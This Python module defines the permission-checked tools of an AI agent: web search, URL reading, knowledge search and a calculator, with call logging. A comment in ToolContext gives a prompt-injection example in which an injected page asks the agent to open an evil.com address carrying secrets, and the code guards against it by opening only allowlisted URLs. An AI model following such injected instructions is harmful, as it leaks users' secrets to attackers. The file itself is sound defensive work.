"""Tools agents may call. Every call is permission-checked, validated, timed and recorded."""

import json
import re
import time
import uuid
from collections.abc import Callable
from dataclasses import dataclass, field
from html import unescape
from typing import Any
from urllib.parse import quote, urldefrag

import httpx2
from bs4 import BeautifulSoup
from pydantic import BaseModel, ConfigDict, Field, ValidationError

from app.config import get_settings
from app.db import session_scope
from app.engine.calculator import CalculatorError, calculate
from app.engine.llm import LLMError
from app.engine.safe_http import USER_AGENT, FetchError, fetch
from app.models import ToolCall
from app.services import knowledge
from app.services.events import log_event

PAGE_CHARS = 8000


class ToolError(Exception):
    """A failure the agent is told about, so it can try something else."""


@dataclass
class Source:
    id: str
    title: str
    url: str | None
    excerpt: str


@dataclass
class ToolContext:
    """What one node's tools can see. Tools get their scope from here, never from the model."""

    workspace_id: uuid.UUID
    execution_id: uuid.UUID
    node_id: str
    allowed: list[str]
    source_prefix: str
    remaining: Callable[[], float]
    # An injected page could ask the agent to "open evil.com/?data=<secrets>". Only addresses
    # the user wrote or a search returned can be opened, so the model cannot invent one.
    readable_urls: set[str] = field(default_factory=set)
    sources: list[Source] = field(default_factory=list)

    def cite(self, title: str, url: str | None, excerpt: str) -> Source:
        title, excerpt = title.replace("\x00", ""), excerpt.replace("\x00", "")
        for source in self.sources:
            if source.url == url and source.title == title:
                if len(excerpt) > len(source.excerpt):
                    source.excerpt = excerpt
                return source
        source = Source(f"{self.source_prefix}.{len(self.sources) + 1}", title, url, excerpt)
        self.sources.append(source)
        return source


class Input(BaseModel):
    model_config = ConfigDict(extra="forbid")


class SearchInput(Input):
    query: str = Field(min_length=2, max_length=300)


class UrlInput(Input):
    url: str = Field(max_length=2000, description="An address returned by web_search")


class CalculatorInput(Input):
    expression: str = Field(max_length=300, description="For example (29 * 12) / 4")


class Hit(BaseModel):
    source_id: str
    title: str
    url: str | None = None
    page: int | None = None
    text: str


class HitsOutput(BaseModel):
    results: list[Hit]


class NumberOutput(BaseModel):
    result: float


def _search_wikipedia(query: str, timeout: float) -> list[tuple[str, str, str]]:
    response = httpx2.get(
        "https://en.wikipedia.org/w/api.php",
        params={"action": "query", "list": "search", "srsearch": query, "srlimit": 5,
                "format": "json"},
        headers={"User-Agent": USER_AGENT},
        timeout=timeout,
    )  # fmt: skip
    response.raise_for_status()
    return [
        (
            hit["title"],
            "https://en.wikipedia.org/wiki/" + quote(hit["title"].replace(" ", "_")),
            unescape(re.sub(r"<[^>]+>", "", hit["snippet"])),
        )
        for hit in response.json().get("query", {}).get("search", [])
    ]


def _search_tavily(query: str, timeout: float) -> list[tuple[str, str, str]]:
    response = httpx2.post(
        "https://api.tavily.com/search",
        json={"query": query, "max_results": 6},
        headers={"Authorization": f"Bearer {get_settings().tavily_api_key}"},
        timeout=timeout,
    )
    response.raise_for_status()
    return [(r["title"], r["url"], r["content"]) for r in response.json()["results"]]


def web_search(ctx: ToolContext, args: SearchInput) -> HitsOutput:
    provider = get_settings().search_provider
    search = _search_tavily if provider == "tavily" else _search_wikipedia
    try:
        found = search(args.query, min(20.0, ctx.remaining()))
    except (httpx2.HTTPError, KeyError, ValueError) as error:
        raise ToolError(f"Web search is unavailable ({type(error).__name__})") from error
    results = []
    for title, url, text in found:
        ctx.readable_urls.add(url)
        source = ctx.cite(title, url, text[:1500])
        results.append(Hit(source_id=source.id, title=title, url=url, text=text[:1500]))
    return HitsOutput(results=results)


def page_text(body: bytes, content_type: str) -> tuple[str | None, str]:
    """Return (title, readable text) for an HTML, PDF or text page."""
    if content_type == knowledge.PDF or body.startswith(b"%PDF-"):
        return None, "\n".join(text for _, text in knowledge.extract_text(body, knowledge.PDF))
    if content_type not in ("text/html", "application/xhtml+xml", "text/plain", ""):
        raise ToolError(f"Pages of type {content_type} cannot be read")
    if content_type == "text/plain":
        return None, body.decode("utf-8", "replace")
    soup = BeautifulSoup(body, "lxml")
    title = soup.title.get_text(strip=True) if soup.title else None
    for tag in soup(["script", "style", "nav", "header", "footer", "aside", "form", "noscript",
                     "svg", "table", "sup"]):  # fmt: skip
        tag.decompose()
    main = soup.find("main") or soup.find("article") or soup.body or soup
    blocks = [
        re.sub(r"\s+", " ", block.get_text(" ")).strip()
        for block in main.find_all(["h1", "h2", "h3", "p", "li"])
    ]
    text = "\n".join(b for b in blocks if len(b) > 2)
    return title, (text or main.get_text(" ", strip=True))


def read_url(ctx: ToolContext, args: UrlInput) -> HitsOutput:
    wanted = urldefrag(args.url)[0]
    if wanted not in {urldefrag(u)[0] for u in ctx.readable_urls}:
        raise ToolError("Only addresses from the task or from web_search results can be opened")
    try:
        page = fetch(wanted, min(20.0, ctx.remaining()))
        title, text = page_text(page.body, page.content_type)
    except FetchError as error:
        raise ToolError(str(error)) from error
    except (ValueError, KeyError) as error:  # pypdf reports damaged files this way
        raise ToolError("The page could not be understood") from error
    text = text.replace("\x00", "")  # PostgreSQL cannot store NUL characters
    if not text.strip():
        raise ToolError("The page has no readable text")
    known = next((s for s in ctx.sources if s.url == args.url), None)
    source = ctx.cite(known.title if known else title or args.url, args.url, text[:PAGE_CHARS])
    return HitsOutput(
        results=[Hit(source_id=source.id, title=source.title, url=args.url, text=text[:PAGE_CHARS])]
    )


def search_knowledge(ctx: ToolContext, args: SearchInput) -> HitsOutput:
    with session_scope() as db:
        passages = knowledge.search_documents(db, ctx.workspace_id, args.query)
    results = []
    for p in passages:
        title = f"{p.document_name}, page {p.page}" if p.page else p.document_name
        source = ctx.cite(title, None, p.content)
        results.append(Hit(source_id=source.id, title=title, page=p.page, text=p.content))
    return HitsOutput(results=results)


def calculator(ctx: ToolContext, args: CalculatorInput) -> NumberOutput:
    try:
        return NumberOutput(result=calculate(args.expression))
    except CalculatorError as error:
        raise ToolError(str(error)) from error


@dataclass(frozen=True)
class Tool:
    name: str
    description: str
    input: type[BaseModel]
    run: Callable[[ToolContext, Any], BaseModel]

    def spec(self) -> dict[str, Any]:
        return {
            "name": self.name,
            "description": self.description,
            "parameters": self.input.model_json_schema(),
        }


TOOLS = {
    tool.name: tool
    for tool in (
        Tool("web_search", "Search the web for pages about a topic.", SearchInput, web_search),
        Tool("read_url", "Read a web page or PDF that web_search returned.", UrlInput, read_url),
        Tool("search_knowledge", "Search this workspace's uploaded documents.", SearchInput,
             search_knowledge),
        Tool("calculator", "Do arithmetic exactly.", CalculatorInput, calculator),
    )
}  # fmt: skip


def execute_tool(ctx: ToolContext, name: str, raw_arguments: str) -> str:
    """Run one call and return JSON for the model. Tool failures are returned, not raised."""
    started = time.monotonic()
    arguments: dict[str, Any] = {}
    result, error = None, None
    try:
        if name not in ctx.allowed or name not in TOOLS:
            raise ToolError(f"This agent is not allowed to use '{name}'")
        tool = TOOLS[name]
        try:
            parsed = tool.input.model_validate_json(raw_arguments or "{}")
        except ValidationError as problem:
            details = "; ".join(e["msg"] for e in problem.errors()[:3])
            raise ToolError(f"Invalid arguments: {details}") from problem
        arguments = parsed.model_dump()
        result = tool.run(ctx, parsed).model_dump_json(exclude_none=True)
    except (ToolError, LLMError) as problem:
        error = str(problem)
    with session_scope() as db:
        db.add(
            ToolCall(
                execution_id=ctx.execution_id,
                node_id=ctx.node_id,
                tool=name[:80],
                arguments=arguments,
                result=result[:4000] if result else None,
                error=error,
                duration_ms=int((time.monotonic() - started) * 1000),
            )
        )
        detail = next(iter(arguments.values()), "")
        log_event(
            db,
            ctx.execution_id,
            "tool.failed" if error else "tool.completed",
            f"{name}: {error or detail}",
            ctx.node_id,
            "warning" if error else "info",
        )
    return result if result is not None else json.dumps({"error": error})
